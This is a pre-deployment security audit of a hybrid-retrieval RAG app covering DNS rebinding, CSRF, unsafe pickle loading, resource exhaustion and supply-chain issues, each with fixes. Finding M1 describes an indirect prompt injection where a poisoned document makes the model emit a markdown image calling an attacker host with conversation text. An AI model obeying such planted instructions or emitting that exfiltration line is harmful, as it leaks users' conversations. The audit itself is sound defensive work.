# Security Audit: Pre-Deployment Findings

**Phase:** Before the app leaves a developer's machine (code, dependencies, repository)
**Codebase:** ProductionRAG hybrid retrieval (CLI + FastAPI server + React UI)
**Audit date:** 2026-12-09 · **Method:** static code review, no exploit was run
**Related:** [audit-during-deployment.md](audit-during-deployment.md) · [audit-post-deployment.md](audit-post-deployment.md)

Fix these in the code or the repository before any shared or hosted deployment. Finding IDs match across all three files.

> **Enforced automatically.** These findings are now release gates: lint rules, the PD-01…PD-10 audit checks and the VM
> preflight in [docs/security/predeploy-audit.md](docs/security/predeploy-audit.md) fail the pipeline if any of them comes back.

**Confidence labels**
- **Confirmed:** read in the code.
- **Plausible:** depends on runtime or browser behaviour that wasn't tested.
- **Unverified:** a CVE claim from memory; check it with `pip-audit` or `npm audit`.

---

## Summary

| ID | Severity | Finding | Confidence |
|----|----------|---------|------------|
| H1 | High | No `Host` header check, so DNS rebinding gives a malicious website full API access | Confirmed (impact depends on the browser) |
| H2 | High | CSRF on the endpoints that change state | Confirmed for form and empty POSTs; plausible for `/api/ask` |
| M1 | Medium | Markdown images in answers can leak data (indirect prompt injection) | Confirmed |
| M2 | Medium | `pickle` and `faiss.read_index` load index and cache files, so writing those files means running code | Confirmed |
| M3 | Medium | Upload and PDF parsing can exhaust memory and CPU | Confirmed |
| L1 | Low | Raw exception text is returned to the client | Confirmed |
| L2 | Low | OpenAPI docs are served without login | Confirmed |
| L3 | Low | File paths are trusted from `manifest.json` | Confirmed |
| L6 | Low | Integrity bugs: CLI cache key; unlocked change to `job["warnings"]` | Confirmed |
| L7 | Low | No security headers (CSP, framing, nosniff) | Confirmed |
| L8 | Info | MD5 chunk IDs collide for identical passages | Confirmed |
| S1 | Medium | Python dependencies aren't pinned and allow versions with known CVEs | Confirmed (CVEs unverified) |
| S3 | Low | Unused `sentence-transformers` pulls in torch and Hugging Face | Confirmed |
| S4 | Low | `rank-bm25` is unmaintained | Confirmed |
| S6 | Low | No CI, static analysis, Dependabot or tests; code came from an external personal repo | Confirmed |
| S7 | Low | Compiled `__pycache__/*.pyc` files are committed | Confirmed (verified harmless in practice) |

---

## High

### H1. DNS rebinding: no `Host` header check
- **Where:** [server/app.py:50](server/app.py#L50). The FastAPI app has no `TrustedHostMiddleware`.
- **Attack:** a page you visit makes its own domain point to `127.0.0.1`. Your browser then treats the API as that page's own site and lets it read the responses.
- **Impact:**
  - Reads every document (`/api/documents/{name}`) and the conversation history.
  - Rewrites the model instructions (`PUT /api/settings`).
  - Deletes documents and burns Gemini credits.
- **Fix:**
  - Add `TrustedHostMiddleware(allowed_hosts=["127.0.0.1", "localhost"])`, plus the real host name once deployed.
  - Require a random per-session token in a custom header (e.g. `X-KB-Token`) that the UI gets from the page it serves.
- **Verify:** `curl -H "Host: evil.example" http://127.0.0.1:8000/api/status` must return 400.
- **Caveat:** newer Chrome versions have Local Network Access and Private Network Access controls that may block this. Don't rely on the browser.

### H2. Cross-site request forgery (CSRF)
- **Where:**
  - `POST /api/documents` (multipart form)
  - `POST /api/reindex`, `/api/cache/clear`, `/api/conversation/reset` (no body)
  - All in [server/app.py](server/app.py)
- **Attack:** these are "simple" requests, so any website can send them blind without a CORS check first.
- **Impact:**
  - Plants attacker documents, which then carry prompt injection (see M1).
  - Triggers repeated full reindexing, which spends money.
  - Wipes the conversation.
- **Plausible, not tested:** `POST /api/ask` with a Blob body sends no `Content-Type`, and FastAPI may still parse that as JSON. That would let an attacker put chosen turns into conversation memory.
- **Fix:**
  - Use the session-token header from H1. A custom header forces a CORS check, which an attacker's site fails.
  - Reject requests whose `Origin` or `Referer` isn't the app's own.
  - Require `Content-Type: application/json` on JSON routes.
- **Verify:** an HTML form on another origin that posts to `/api/reindex` gets 403.

---

## Medium

### M1. Markdown images in answers can leak data
- **Where:** [web/src/pages/Ask.jsx:73](web/src/pages/Ask.jsx#L73). `ReactMarkdown` has no `img` override, and the default URL handling allows `https:`.
- **Attack:** a poisoned document tells the model to output `![](https://attacker/?d=<conversation text>)`. The browser loads the image and sends the data.
- **Also:** links in model output open in a new tab, so phishing links can appear inside trusted answers.
- **Fix:**
  - Add `disallowedElements={['img']}`, or render images as text.
  - Show external links as plain text, or only allow known domains.
- **Note:** this closes the exfiltration channel. It doesn't stop a poisoned document from steering answers.

### M2. Unsafe loading of index and cache files
- **Where:**
  - [core/bm25_store.py:49](core/bm25_store.py#L49) (`pickle.load`)
  - [core/vector_store.py:62](core/vector_store.py#L62) (`pickle.load`, `faiss.read_index`)
  - [core/cache.py:15](core/cache.py#L15) (`diskcache`, which uses pickle by default)
- **Impact:** anyone who can write to `.index/` or `.cache/` can run code on the machine. That includes a shared volume, a synced folder, or a "prebuilt index" someone sends you.
- **Fix:**
  - Store metadata as JSON and vectors as `.npy` (`allow_pickle=False`), and rebuild BM25 from the text when loading.
  - Use `diskcache` with `JSONDisk`.
- **Verify:** `grep -rn pickle core/ server/` returns nothing.

### M3. Upload and PDF parsing exhaust resources
- **Where:**
  - [server/app.py:113](server/app.py#L113): `await f.read()` loads each whole file before the 25 MB check, with no limit on file count or total size.
  - [server/kb.py:354](server/kb.py#L354): `PdfReader` runs in the request.
  - `extract_text` runs in a background thread with no timeout.
- **Impact:** one request can exhaust memory, and a crafted PDF (compression bomb or parser loop) can hang a worker.
- **Fix:**
  - Read uploads in chunks with a byte cap per file and per request, and limit the file count (e.g. 20).
  - Parse PDFs in a child process with CPU and memory limits and a time limit.

---

## Low / Info

### L1. Internal details in error messages
- **Where:** [server/kb.py:108](server/kb.py#L108) returns `Something went wrong: {msg[:200]}`.
- **Fix:** log the full exception on the server and return a generic message with a correlation ID.

### L2. API docs served without login
- **Where:** [server/app.py:50](server/app.py#L50), at `/api/docs` and `/api/openapi.json`.
- **Fix:** turn them off in production (`docs_url=None, openapi_url=None`), controlled by an environment variable.

### L3. File paths trusted from the manifest
- **Where:** [server/kb.py:418](server/kb.py#L418) and [server/kb.py:577](server/kb.py#L577). `_abs(d["path"])` accepts absolute paths from `manifest.json` or the CLI metadata.
- **Impact:** a tampered manifest makes the app read any local `.pdf` or `.txt`, then show it through `/api/documents/{name}`.
- **Fix:** resolve paths and require them to sit under `files/`, the way `_archive_file` already does.

### L6. Integrity bugs
- **CLI cache key:** [rag/pipeline.py:102](rag/pipeline.py#L102) keys the cache only on the turn count, so answers go stale after documents change. Key it on the index version and the question.
- **Race:** [server/kb.py:440](server/kb.py#L440) appends to `job["warnings"]` without holding the lock.

### L7. Missing security headers
- **Add:**
  - `Content-Security-Policy: default-src 'self'; img-src 'self' data:; frame-ancestors 'none'`
  - `X-Content-Type-Options: nosniff`
  - `Referrer-Policy: no-referrer`
- **Effect:** the CSP `img-src` also backs up the M1 fix.

### L8. MD5 chunk IDs
- **Where:** [core/document_processor.py:19](core/document_processor.py#L19).
- **Issue:** identical text in two documents gets the same ID, so citations can merge. This isn't a security issue in itself.
- **Fix:** hash the source, page, index and text together, using SHA-256.

---

## Supply chain (repository and dependencies)

### S1. Unpinned Python dependencies
- **Where:** [requirements.txt](requirements.txt) and [requirements-server.txt](requirements-server.txt). Everything is `>=`, with no lockfile and no hashes.
- **Risk:**
  - Any new release, including a compromised one, installs automatically.
  - The minimum versions allow vulnerable releases. *Unverified, confirm with `pip-audit`:*
    - `python-multipart` < 0.0.18 (DoS)
    - Starlette's `FileResponse` Range-header DoS. Starlette comes in through `fastapi>=0.115`, and this app uses `FileResponse`.
    - pypdf before 6.x (several DoS fixes)
  - `google-genai>=0.7.0` is a very old minimum.
- **Fix:** generate a lock with hashes (`uv pip compile --generate-hashes` or `pip-compile --generate-hashes`), and install with `--require-hashes`.

### S3. Unused heavy dependency
- **Where:** `sentence-transformers` in [requirements.txt](requirements.txt). Nothing imports it, because [core/reranker.py](core/reranker.py) uses Gemini embeddings.
- **Risk:** it pulls in torch, transformers and huggingface-hub, a large attack surface that does nothing here.
- **Fix:** remove it.

### S4. Unmaintained package
- **Where:** `rank-bm25` has one maintainer and has been dormant for years.
- **Fix:** vendor the roughly 100 lines this app uses, or switch to a maintained library such as `bm25s`.

### S5. npm dependencies (already in good shape)
- **Status:**
  - Versions are pinned exactly in [web/package.json](web/package.json).
  - All 156 lockfile entries come from `registry.npmjs.org` with integrity hashes.
  - Only `fsevents` has an install script.
- **To do:** run `npm audit --omit=dev`; no CVE check has been done yet.

### S6. Code origin and missing controls
- **Origin:** the repo comes from an external personal GitHub account. The first commit, "Add files via upload", was not reviewed.
- **Missing:** CI, static analysis, secret scanning, Dependabot or Renovate, and tests.
- **Fix:**
  - Re-host under the organization.
  - Add branch protection.
  - Add CI that runs `pip-audit`, `npm audit`, `bandit`, `semgrep` and `gitleaks`.

### S7. Committed bytecode
- **Where:** 11 tracked files under `core/__pycache__/` and `rag/__pycache__/`, even though `.gitignore` excludes them.
- **Checked:** they use the timestamp mode, so a fresh clone regenerates them and they don't run in place of the source.
- **Why still fix:** binary files are a code-review blind spot.
- **Fix:** `git rm -r --cached core/__pycache__ rag/__pycache__`.

### Clean
- No secrets in git history (only the `<your_api_key>` placeholder), and `.env` was never committed.
- The bundled PDF has no JavaScript, Launch actions or embedded files; its one `/OpenAction` is a harmless "fit to width".

---

## Pre-deployment exit checklist

- [ ] H1/H2: `Host` allowlist, `Origin` check and session-token header are in place, with a test for each
- [ ] M1: images turned off in rendered answers; external links filtered
- [ ] M2: no `pickle` in the codebase; cache uses JSON storage
- [ ] M3: upload caps per file, per request and on file count; PDFs parsed in a limited child process
- [ ] L1/L2/L3/L7: generic errors, docs off, paths kept under `files/`, security headers set
- [ ] S1: Python lockfile with hashes committed; `pip-audit` clean
- [ ] S3/S4: `sentence-transformers` removed; BM25 plan decided
- [ ] S5: `npm audit` clean
- [ ] S6: CI with dependency audits, static analysis and secret scanning; branch protection on
- [ ] S7: `.pyc` files untracked
